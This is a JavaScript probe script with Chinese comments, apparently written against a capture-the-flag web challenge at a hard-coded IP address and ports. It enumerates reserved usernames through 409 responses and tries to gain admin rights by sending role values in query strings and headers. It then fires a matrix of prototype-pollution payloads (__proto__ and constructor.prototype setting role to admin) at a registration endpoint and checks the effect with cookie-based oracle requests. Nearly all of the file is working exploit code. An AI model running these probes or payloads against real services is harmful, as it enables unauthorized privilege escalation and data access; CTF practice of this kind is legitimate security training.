// probe52: 干净实例上的 ① 原型键 409 指纹 ② query/header 传 role ③ 深合并污染 + 双 oracle
const HOST = '110.42.47.164';
const PORTS = [32078, 32088, 32062]; // 尽量干净的实例
const PWD = 'Passw0rd!';

async function j(port, path, opts = {}) {
  const r = await fetch(`http://${HOST}:${port}${path}`, opts);
  const text = await r.text();
  const sc = r.headers.get('set-cookie') || '';
  const sid = (sc.match(/sid=([0-9a-f]+)/) || [])[1];
  return { status: r.status, text, sid };
}

const oracles = async (port) => {
  const a = await j(port, '/api/me', { headers: { cookie: 'sid=__proto__' } });
  const b = await j(port, '/api/me', { headers: { cookie: 'sid=constructor' } });
  const c = await j(port, '/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: 'sid=__proto__' } });
  return `me(__proto__)=${a.status} me(constructor)=${b.status} cos(__proto__)=${c.status}:${c.text.length}`;
};

const port = PORTS[0];
console.log('=== 端口', port);
console.log('baseline:', await oracles(port));

// ① 原型键 / 可疑键在干净实例上的状态
console.log('\n=== ① 干净实例上的键状态');
const keys = ['length', 'name', 'call', 'apply', 'bind', 'then', 'constructor', '__proto__', 'prototype',
  'toString', 'valueOf', 'hasOwnProperty', '__defineGetter__', '__defineSetter__', '__lookupGetter__',
  '__lookupSetter__', 'isPrototypeOf', 'propertyIsEnumerable', 'toLocaleString', 'arguments', 'caller',
  'eval', 'role', 'password', 'username', 'admin', 'administrator', 'root', 'coinsheep', 'isctf',
  'owner', 'webmaster', 'master', 'sys', 'web', 'www', 'tmp', 'dev', 'ftp', 'dns'];
for (const k of keys) {
  const r = await j(port, '/api/register', {
    method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ username: k, password: PWD }),
  });
  console.log(`  ${String(r.status).padEnd(4)} ${k}  ${r.status === 409 ? 'RESERVED' : r.status === 400 ? 'INVALID' : 'FREE'}`);
}

// ② query / header 传 role
console.log('\n=== ② register/login 通过 query & header 传 role');
const qs = ['role=admin', 'is_admin=1', 'isAdmin=true', 'admin=1', 'user_role=admin', 'type=admin', 'level=admin', 'Role=admin'];
const hs = [
  { 'X-Role': 'admin' }, { 'X-Admin': 'true' }, { Role: 'admin' }, { 'X-User-Role': 'admin' },
  { 'X-Is-Admin': '1' }, { 'X-User': 'admin' }, { 'X-Username': 'admin' },
];
let n = 0;
for (const q of qs) {
  const u = 'q' + (n++) + Math.random().toString(36).slice(2, 6);
  const r = await j(port, `/api/register?${q}`, {
    method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ username: u, password: PWD }),
  });
  if (r.sid) {
    const me = await j(port, '/api/me', { headers: { cookie: 'sid=' + r.sid } });
    console.log(`  ?${q.padEnd(16)} => ${r.status} ${me.text}`);
  } else console.log(`  ?${q.padEnd(16)} => ${r.status} ${r.text.slice(0, 60)}`);
}
for (const h of hs) {
  const u = 'h' + (n++) + Math.random().toString(36).slice(2, 6);
  const r = await j(port, '/api/register', {
    method: 'POST', headers: { 'content-type': 'application/json', ...h },
    body: JSON.stringify({ username: u, password: PWD }),
  });
  if (r.sid) {
    const me = await j(port, '/api/me', { headers: { cookie: 'sid=' + r.sid } });
    console.log(`  ${JSON.stringify(h).padEnd(26)} => ${r.status} ${me.text}`);
  } else console.log(`  ${JSON.stringify(h).padEnd(26)} => ${r.status} ${r.text.slice(0, 60)}`);
}

// ③ 深合并污染（raw JSON），每次后测 oracle
console.log('\n=== ③ 原型污染 payload 矩阵（raw JSON）');
const payloads = [
  '{"username":"%U%","password":"p","__proto__":{"role":"admin","username":"admin"}}',
  '{"username":"%U%","password":"p","__proto__":{"role":"admin"}}',
  '{"username":"%U%","password":"p","constructor":{"prototype":{"role":"admin"}}}',
  '{"username":"%U%","password":"p","profile":{"__proto__":{"role":"admin"}}}',
  '{"username":"%U%","password":"p","user":{"__proto__":{"role":"admin"}}}',
  '{"username":"%U%","password":"p","meta":{"constructor":{"prototype":{"role":"admin"}}}}',
  '{"username":"%U%","password":"p","a":{"b":{"__proto__":{"role":"admin"}}}}',
  '{"username":"%U%","password":"p","__proto__.role":"admin"}',
  '{"username":"%U%","password":"p","__proto__":{"role":"admin","isAdmin":true,"is_admin":true,"admin":true}}',
  '{"__proto__":{"role":"admin"},"username":"%U%","password":"p"}',
  '{"username":"%U%","password":"p","__proto__":null}',
  '{"username":"%U%","password":"p","toString":{"role":"admin"}}',
];
let i = 0;
for (const p of payloads) {
  const u = 'pp' + (i++) + Math.random().toString(36).slice(2, 6);
  const body = p.replace('%U%', u);
  const r = await fetch(`http://${HOST}:${port}/api/register`, {
    method: 'POST', headers: { 'content-type': 'application/json' }, body,
  });
  const text = await r.text();
  const sc = r.headers.get('set-cookie') || '';
  const sid = (sc.match(/sid=([0-9a-f]+)/) || [])[1];
  let me = '';
  if (sid) me = (await j(port, '/api/me', { headers: { cookie: 'sid=' + sid } })).text;
  const o = await oracles(port);
  console.log(`  ${r.status} ${JSON.stringify(body).slice(0, 90)}`);
  console.log(`      me=${me}  oracle=${o}`);
}
